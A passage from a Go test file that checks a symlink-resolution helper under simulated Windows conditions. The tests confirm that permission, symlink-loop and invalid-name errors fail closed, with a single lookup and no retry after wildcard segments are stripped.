					t.Fatalf("evalSweepSymlinksWithMissingTailUsing(%q) = %q, want %q", relTarget, got, want)
				}
			}
		})
	}

	// Non-wildcard / non-invalid-name errors under Windows simulation must fail
	// closed instead of stripping wildcard segments and walking up.
	t.Run("windows_non_wildcard_errors_fail_closed", func(t *testing.T) {
		loopErr := errors.New("EvalSymlinks: too many links")
		failCases := []struct {
			name    string
			target  string
			evalErr error
			wantErr error
		}{
			{
				name:    "permission error",
				target:  filepath.Join(ws, "sub", "*.go"),
				evalErr: os.ErrPermission,
				wantErr: os.ErrPermission,
			},
			{
				name:    "symlink loop error",
				target:  filepath.Join(ws, "sub", "*.go"),
				evalErr: loopErr,
				wantErr: loopErr,
			},
			{
				name:   "non-wildcard invalid name before wildcard leaf",
				target: filepath.Join(ws, "bad:name", "*.go"),
				evalErr: &os.PathError{
					Op:   "CreateFile",
					Path: filepath.Join(ws, "bad:name"),
					Err:  windowsErrorInvalidName,
				},
				wantErr: windowsErrorInvalidName,
			},
		}
		for _, tc := range failCases {
			evalCalls := 0
			resolved, evalErr := evalSweepSymlinksWithMissingTailUsing(tc.target, "windows", func(string) (string, error) {
				evalCalls++
				return "", tc.evalErr
			})
			if evalErr == nil || !errors.Is(evalErr, tc.wantErr) {
				t.Fatalf("%s: got (%q, %v), want error matching %v", tc.name, resolved, evalErr, tc.wantErr)
			}
			if evalCalls != 1 {
				t.Fatalf("%s: evalSymlinks called %d times, want 1 (must not strip wildcard and retry)", tc.name, evalCalls)
			}
		}
	})
}

func jsonString(t *testing.T, value string) string {
	t.Helper()
	b, err := json.Marshal(value)
	if err != nil {
		t.Fatalf("json.Marshal(%q): %v", value, err)
	}
	return string(b)
}
